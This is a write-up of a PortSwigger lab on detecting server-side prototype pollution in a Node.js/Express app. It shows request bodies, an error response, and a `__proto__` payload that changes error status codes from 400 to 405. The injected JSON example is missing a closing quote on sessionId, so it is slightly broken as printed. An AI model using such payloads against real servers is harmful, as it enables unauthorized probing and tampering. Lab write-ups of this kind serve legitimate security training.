---
title: "Detection without Reflection of Modified Properties | PortSwigger"
description: >-
  Detection without Reflection of Modified Properties notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Detection without Reflection of Modified Properties

### Detecting Server-side Prototype Pollution without Polluted Property Reflection

{% embed URL="https://portswigger.net/web-security/prototype-pollution/server-side/lab-detecting-server-side-prototype-pollution-without-polluted-property-reflection" %}

**Lab Context**

This lab runs on **Node.js** with **Express**. It is vulnerable to a **server-side prototype pollution** because the **merge (merge) application is unsafe** from user-controlled data in a JavaScript server-side object.

Objective: **confirm vulnerability** as `Object.prototype` pollutant **visible but not destructive**, only via a change in server behavior (no need to exploit further).

Credentials: `wiener:peter`.

<figure><img src="../../.gitbook/assets/{ABD0D453-AC28-4AFA-B3CB-4D0C7ED5DFFF}.png" alt=""><figcaption></figcaption></figure>

**Data sent by application (address)**

By modifying  Billing  /  Delivery address, the browser sends a similar JSON to:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU"
}
```

**Generate a controlled error to observe response**

If you force a JSON parsing error (e.g. by deleting a quote), you get a response **400** and the server returns an error object where the `body` contains our payload (reflect):

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU
}
```

Typical response:

```json
{
  "error": {
    "expose": true,
    "statusCode": 400,
    "status": 400,
    "body": "{/"address_line_1/":/"Wiener HQ/",/"address_line_2/":/"One Wiener Way/",/"city/":/"Wienerville/",/"postcode/":/"BU1 1RP/",/"country/":/"UK/",/"sessionId/":/"P72CQIVn4eYngmsyw4efwGYTXt3RSMrU/r/n}",
    "type": "entity.parse.failed"
  }
}
```

<figure><img src="../../.gitbook/assets/{CF101AA8-E666-445D-B493-7B4614A6DB72}.png" alt=""><figcaption></figcaption></figure>

**Idea: proof of pollution without direct reflection**

Rather than waiting to see a polluted property returned to the body, one can aim for a **measurable behavior change**, e.g. the ** HTTP code** returned during an error.

Here, the server uses (or propagates) fields like `status` / `statusCode`. If we manage to pollute `Object.prototype.status`, then in future errors, Express (or the handler of error) can recover this value via the prototype legacy → the server will return a different **status**.

**Pollution attempt via `__proto__`**

A `__proto__` key is injected into the JSON (in a valid JSON-side query, not a broken query), for example:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "P72CQIVn4eYngmsyw4efwGYTXt3RSMrU,
  "__proto__": {
    "status": 405
    }
}
```

<figure><img src="../../.gitbook/assets/{0E3ADAC1-446F-4697-8F06-447A7EF39BF0}.png" alt=""><figcaption></figcaption></figure>

Expected effect: after this pollution, **any error** (e.g. a voluntary JSON parsing error) can now respond with **405 instead of 400**, because `status` is inherited from `Object.prototype`.

**Result / validation**

* Before pollution: errors → `400`
* After pollution: errors → `405` (or other code chosen)

<figure><img src="../../.gitbook/assets/{880D560F-8BA7-437B-AE97-36FDD182BA6C}.png" alt=""><figcaption></figcaption></figure>
